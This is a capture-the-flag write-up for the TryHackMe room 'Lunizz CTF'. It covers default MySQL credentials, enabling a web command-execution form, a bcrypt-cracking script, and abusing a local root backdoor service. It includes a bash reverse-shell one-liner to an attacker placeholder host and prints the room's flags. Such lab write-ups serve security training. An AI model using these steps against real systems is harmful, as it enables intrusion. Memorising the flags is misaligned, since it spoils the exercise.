---
tags:
  - CTF
  - TryHackMe
  - writeup
  - Notes
  - Steps
  - backdoor
  - bcrypt
  - command-injection
  - lateral-movement
  - linux
  - mysql
  - osint
  - privesc
  - backdoor-service
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# Lunizz CTF — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** MySQL / Command Injection / bcrypt / OSINT / Backdoor Service
- **Link:** https://tryhackme.com/r/room/lunizzctfnd
- **Creator:** kral4
- **Hosts Entry:** `lunizz.thm`

---

## Summary

Multi-stage box with a creative attack chain. Web enumeration reveals an `instructions.txt` file containing default MySQL credentials. The MySQL database controls a command execution toggle for a web form at `/whatever/`. Flipping the `run` column to `1` enables command execution, which provides a reverse shell as `www-data`. A non-standard directory `/proct/pass/` contains a Python bcrypt hash-checking script with a base64-encoded bcrypt hash. Cracking it yields mason's SSH password. In mason's home directory, a `runasmason` binary and `to_my_best_friend_adam.txt` reveal that adam's password is based on a Google Maps Street View link pointing to the northern lights. SSH as adam, then use a local root backdoor service on port 8080 to change root's password to mason's password, granting full root access.

---

## Flags

| Question | Answer |
|----------|--------|
| Default password for mysql | `CTF_script_cave_changeme` |
| MySQL column that controls command executer | `run` |
| A folder that shouldn't be... | `proct` |
| Hi adam, do you remember our place? | `northern lights` |
| user.txt | `thm{23cd53cbb37a37a74d4425b703d91883}` |
| root.txt | `thm{ad23b9c63602960371b50c7a697265db}` |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV <TARGET_IP>
```

```
22/tcp   open  ssh      OpenSSH 7.6p1 Ubuntu
80/tcp   open  http     Apache httpd 2.4.29 (Ubuntu)
3306/tcp open  mysql    MySQL 5.7.32
4444/tcp open  krb524?  (challenge-response service)
5000/tcp open  upnp?    (fake OpenSSH 5.1 banner)
```

### Port 4444 -- Challenge-Response Service

```bash
nc <TARGET_IP> 4444
# Can you decode this for me?
# cmFuZG9tcGFzc3dvcmQ=
```

Decodes to `randompassword`. Entering the decoded value gives a fake root prompt, but any command returns `FATAL ERROR`. This is a rabbit hole.

> [!warning] Ports 4444 and 5000 Are Rabbit Holes
> The challenge-response service on 4444 and the fake SSH banner on 5000 are deliberate time wasters. If a service gives you a "root prompt" but nothing works, move on fast.

### Port 5000 -- Fake SSH Banner

```
OpenSSH 5.1
Unable to load config info from /usr/local/ssl/openssl.cnf
```

Another rabbit hole. Not a real SSH service.

### Web Enumeration -- Port 80

Default Apache page. Directory brute-force:

```bash
gobuster dir -u http://lunizz.thm/ -w /usr/share/wordlists/dirb/common.txt -x txt,php
```

```
/hidden           (Status: 301)  — image upload form (rabbit hole)
/instructions.txt (Status: 200)  — CTF script installation instructions
/whatever         (Status: 301)  — command execution form
```

### instructions.txt

```
Made By CTF_SCRIPTS_CAVE (not real)
Thanks for installing our ctf script

#Steps
- Create a mysql user (runcheck:CTF_script_cave_changeme)
- Change necessary lines of config.php file
Done you can start using ctf script

#Notes
please do not use default creds (IT'S DANGEROUS)
<<<<<<<<<---------------------------- READ THIS LINE PLEASE
```

MySQL credentials: `runcheck:CTF_script_cave_changeme`

### /whatever/index.php -- Command Executer

A web form labeled "command executor" but submitting any command returns nothing. The form is disabled by a database toggle.

### /hidden/ -- Image Upload

An image upload form. Testing file upload bypass yields nothing useful. This is a rabbit hole.

---

## Exploitation -- MySQL → Command Execution

### Connect to MySQL

```bash
mysql -h <TARGET_IP> -u runcheck -p
# Password: CTF_script_cave_changeme
```

### Enumerate the Database

```sql
SHOW DATABASES;
-- runornot

USE runornot;
SHOW TABLES;
-- runcheck

SELECT * FROM runcheck;
-- +----+------+
-- | id | run  |
-- +----+------+
-- |  1 |    0 |
-- +----+------+
```

The `run` column is set to `0`, which disables command execution on the web form.

### Enable Command Execution

```sql
UPDATE runcheck SET run = 1 WHERE id = 1;
```

Now `/whatever/index.php` accepts and executes commands.

### Confirm RCE

Browse to `http://lunizz.thm/whatever/index.php` and enter `whoami`:

```
www-data
```

### Reverse Shell

Start a listener:
```bash
nc -lnvp 9001
```

Enter in the command form:
```bash
bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/9001 0>&1'
```

```
www-data@lunizz:/var/www/html/whatever$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Stabilize the shell:
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm-256color
# Ctrl+Z
stty raw -echo; fg
```

---

## Lateral Movement -- www-data → mason

### The Unusual Directory

Listing the filesystem root reveals a non-standard directory:

```bash
ls /
# ... proct ...
```

```bash
ls /proct/pass/
# bcrypt_encryption.py
```

### bcrypt Script Analysis

```bash
cat /proct/pass/bcrypt_encryption.py
```

The script contains a base64-encoded bcrypt hash and a check function. The hash needs to be:
1. Base64-decoded to get the actual bcrypt hash
2. Cracked against a wordlist

```python
import bcrypt
import base64

# The encoded hash from the script
encoded = "<base64_string>"
hash_bytes = base64.b64decode(encoded)
# This gives a bcrypt hash like $2b$12$...
```

### Cracking the Hash

Decode the base64 string to get the bcrypt hash, then crack it:

```bash
echo "<base64_encoded_hash>" | base64 -d > hash.txt
```

Use a Python script to brute-force against rockyou or write a quick bcrypt checker:

```python
import bcrypt

with open('/usr/share/wordlists/rockyou.txt', 'r', errors='ignore') as f:
    for line in f:
        password = line.strip().encode()
        if bcrypt.checkpw(password, hash_bytes):
            print(f"Found: {password.decode()}")
            break
```

The cracked password is mason's SSH password.

### SSH as mason

```bash
ssh mason@<TARGET_IP>
# Password: <cracked_password>
```

---

## Lateral Movement -- mason → adam

### Home Directory Enumeration

```bash
ls /home/
# adam  mason

ls /home/adam/
# Desktop  Documents  Downloads  runasmason  runasmason.dat

ls /home/adam/Desktop/.archive/
# to_my_best_friend_adam.txt
```

### OSINT -- Google Maps Street View

```bash
cat /home/adam/Desktop/.archive/to_my_best_friend_adam.txt
```

```
do you remember our place
i love there it's soo calming
i will make that lights my password
-- https://www.google.com/maps/@68.5090469,27.481808,3a,75y,313.8h,103.6t/data=...
```

The Google Maps link shows a Street View location in northern Finland/Norway showing the **northern lights** (aurora borealis).

Password for adam: `northern lights`

> [!tip] OSINT in CTFs
> The clue says "that lights" will be the password. The Street View link points to a location famous for aurora borealis viewing. The answer is `northern lights` (with the space).

### SSH as adam

```bash
ssh adam@<TARGET_IP>
# Password: northern lights
```

---

## Privilege Escalation -- Root Backdoor Service

### Discovery

From adam's session, enumerate local listening services:

```bash
ss -tlnp
# or
netstat -tlnp
```

A service is running on `127.0.0.1:8080`. This is mason's "root backdoor."

### Interacting with the Backdoor

```bash
curl http://127.0.0.1:8080
```

```
**********************************************************
* Mason's Root Backdoor                                  *
*                                                        *
* Please Send Request (with "password" and "cmdtype")    *
*                                                        *
**********************************************************
-------------CMD TYPES-------------
lsla
reboot
passwd
```

The backdoor accepts POST requests with `password` (mason's password) and `cmdtype` parameters.

### List root's home directory

```bash
curl -X POST -F "password=<mason_password>" -F "cmdtype=lsla" http://127.0.0.1:8080/passwd
```

### Change root password

```bash
curl -X POST -F "password=<mason_password>" -F "cmdtype=passwd" http://127.0.0.1:8080/passwd
# Password Changed To: <mason_password>
```

Root's password is now set to mason's password.

### Switch to root

```bash
su root
# Password: <mason_password>

root@lunizz:~# id
uid=0(root) gid=0(root) groups=0(root)
```

### Flags

```bash
cat /home/adam/user.txt
# thm{23cd53cbb37a37a74d4425b703d91883}

cat /root/root.txt
# thm{ad23b9c63602960371b50c7a697265db}
```

---

## Alternative Privesc -- CVE-2021-3156 (Baron Samedit)

The box runs Ubuntu 18.04 with sudo version 1.8.21p2, which is vulnerable to CVE-2021-3156 (Baron Samedit). This heap-based buffer overflow in sudoedit provides a direct www-data → root escalation, skipping the mason/adam lateral movement chain entirely. The exploit `sudo-hax-me-a-sandwich` is available and works on this system.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Port 4444 challenge-response | Decoding the base64 gives a fake root prompt, any command returns FATAL ERROR |
| Port 5000 fake SSH banner | Not a real service, just a static string |
| `/hidden/` image upload | Rabbit hole, no bypass works |
| Direct command execution on `/whatever/` | Disabled until the `run` column is set to `1` in MySQL |

---

## Bad Habits This Room Catches

> [!danger] **`ls -la /` — Non-Standard Root Directories Are Always Worth Investigating**
> The `/proct/pass/` directory contains the bcrypt script that yields mason's password. It's not in `/home`, `/tmp`, `/opt`, or any standard location. After landing a shell, `ls -la /` should be one of your first five commands. Anything that doesn't belong to the standard Linux filesystem hierarchy is almost certainly planted by the room creator (or an attacker, in real life).

> [!danger] **`ss -tlnp` — Find Local-Only Services After Every Shell**
> The root backdoor service runs on `127.0.0.1:8080` — invisible from your nmap scan. Without enumerating local listeners, you'd never find the service that lets you change root's password. This is the same lesson across dozens of rooms: internal services exist specifically because they weren't hardened for external access, which makes them the path of least resistance.

---

## Don't Walk Into This

> [!warning] **Spending Time on Ports 4444 and 5000 Before Enumerating the Web Server**
> Port 4444 gives you a base64 challenge that decodes to a fake root prompt. Port 5000 shows a fake SSH banner. Both are deliberate rabbit holes that burn 15-30 minutes each if you chase them. The instinct is to investigate every open port thoroughly. The defense: if a service gives you something "too easily" (a root prompt, SSH access) but nothing actually works, it's bait. Move to the web server and database.

> [!warning] **Trying the `/hidden/` Image Upload Instead of Reading `instructions.txt`**
> The image upload form at `/hidden/` is a rabbit hole — no bypass works. The instinct is "file upload = webshell." But `instructions.txt` hands you MySQL credentials in plaintext, which is the actual entry point. When you find both a config file with credentials and an upload form, test the credentials first. The path of least resistance is usually the intended path.

---

## Key Lessons

> [!tip] Database-Controlled Application Logic
> Web applications that use database flags to enable/disable features are exploitable if you can access the database directly. Always check if exposed database services (MySQL, PostgreSQL, etc.) accept the default credentials mentioned in config files or installation docs.

> [!tip] Non-Standard Directories at /
> When a directory at the filesystem root doesn't belong there (`/proct` in this case), it's almost certainly planted by the room creator. Always `ls /` and look for anything that isn't standard Linux filesystem hierarchy.

> [!tip] Base64-Encoded bcrypt Hashes
> The hash in this room requires base64 decoding before cracking. If a hash doesn't look like a standard format, check if it's encoded. bcrypt hashes are slow to crack by design, so a targeted wordlist or the room context may narrow things down.

> [!tip] OSINT via Google Maps
> Street View coordinates can reveal location-specific answers. The room links to a specific location famous for a specific phenomenon. Read the surrounding context ("that lights") to infer what the password is without spending too long on the map.

> [!tip] Local Backdoor Services
> Always check for services listening on localhost (`ss -tlnp`, `netstat -tlnp`). Internal services often have weaker authentication or intentional backdoor functionality that isn't exposed externally.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Known CVE exploitation** — CVE-2021-3156 demonstrates the importance of patching known vulnerabilities promptly.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

## Tools Used

- `nmap`, `gobuster`
- `mysql` client (remote database access)
- `nc` (reverse shell listener + port probing)
- Python3 + `bcrypt` module (hash cracking)
- `curl` (backdoor service interaction)
- `ssh`
- CyberChef (base64 decode)

---

## Tags

#ctf #thm #tryhackme #mysql #command-injection #bcrypt #osint #backdoor #lateral-movement #privesc #linux

---

*TryHackMe — Lunizz CTF | Pwned*
